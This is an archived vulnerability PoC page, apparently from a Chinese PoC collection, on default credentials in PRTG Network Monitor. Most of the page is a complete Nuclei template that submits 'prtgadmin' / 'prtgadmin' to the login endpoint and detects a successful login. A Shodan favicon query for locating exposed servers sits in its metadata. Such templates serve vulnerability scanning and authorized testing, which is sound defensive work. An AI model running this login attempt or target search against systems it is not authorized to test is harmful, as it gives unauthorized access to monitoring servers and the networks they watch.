---
title: 'prtg-default-login: PRTG Network Monitor - Hardcoded Credentials'
cve: ''
severity: 高危
type: ''
vendor: paessler
product: PRTG Network Monitor
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/prtg/prtg-default-login.yaml
biupoc_url: https://poc.biu.life/ti/lk0gaIAamS4A2Ssxhw8cKejgISfT1LGieW49J0hJnT9gcugG9a3EAJ4wEQW2MWWRljPHiJGEHo_XS4vLluPqwWsfzYPj5V7l177__4u7pxGzdeG1XY5tcg
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/prtg/prtg-default-login.yaml
- https://www.tenable.com/plugins/nessus/51875
- https://www.paessler.com/manuals/prtg/login
- https://helpdesk.paessler.com/en/support/solutions/articles/76000045327-what-s-the-login-name-and-password-for-the-prtg-web-interface-how-do-i-change-it-
- https://s4e.io/tools/prtg-network-monitor-default-login-scanner
---

# prtg-default-login: PRTG Network Monitor - Hardcoded Credentials

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lk0gaIAamS4A2Ssxhw8cKejgISfT1LGieW49J0hJnT9gcugG9a3EAJ4wEQW2MWWRljPHiJGEHo_XS4vLluPqwWsfzYPj5V7l177__4u7pxGzdeG1XY5tcg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PRTG Network Monitor
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PRTG Network Monitor contains a hardcoded credential vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: prtg-default-login

info:
  name: PRTG Network Monitor - Hardcoded Credentials
  author: johnk3r
  severity: high
  description: PRTG Network Monitor contains a hardcoded credential vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://www.paessler.com/manuals/prtg/login
  classification:
    cwe-id: CWE-798
    cpe: cpe:2.3:a:paessler:prtg_network_monitor:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: http.favicon.hash:-655683626
    product: prtg_network_monitor
    vendor: paessler
  tags: prtg,default-login,vuln

http:
  - raw:
      - |
        POST /public/checklogin.htm HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        loginurl=&username={{username}}&password={{password}}

    attack: pitchfork
    payloads:
      username:
        - prtgadmin
      password:
        - prtgadmin

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - "OCTOPUS"
          - "/home"
        condition: and

      - type: status
        status:
          - 302
# digest: 4a0a004730450220473987a736a6dcee95a86fd0ef6356bb6bccba40bde9b152968c6ac678ee55d5022100d7cdadca38a302563c4c1d4678fc5535ccfa03faecaaba0cc405782a4f711004:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_prtg-default-login-prtg-network-monitor-hardcoded-credentials.yaml`](../../pocs/2025/2025_prtg-default-login-prtg-network-monitor-hardcoded-credentials.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/prtg/prtg-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/prtg/prtg-default-login.yaml
- https://www.tenable.com/plugins/nessus/51875
- https://www.paessler.com/manuals/prtg/login
- https://helpdesk.paessler.com/en/support/solutions/articles/76000045327-what-s-the-login-name-and-password-for-the-prtg-web-interface-how-do-i-change-it-
- https://s4e.io/tools/prtg-network-monitor-default-login-scanner
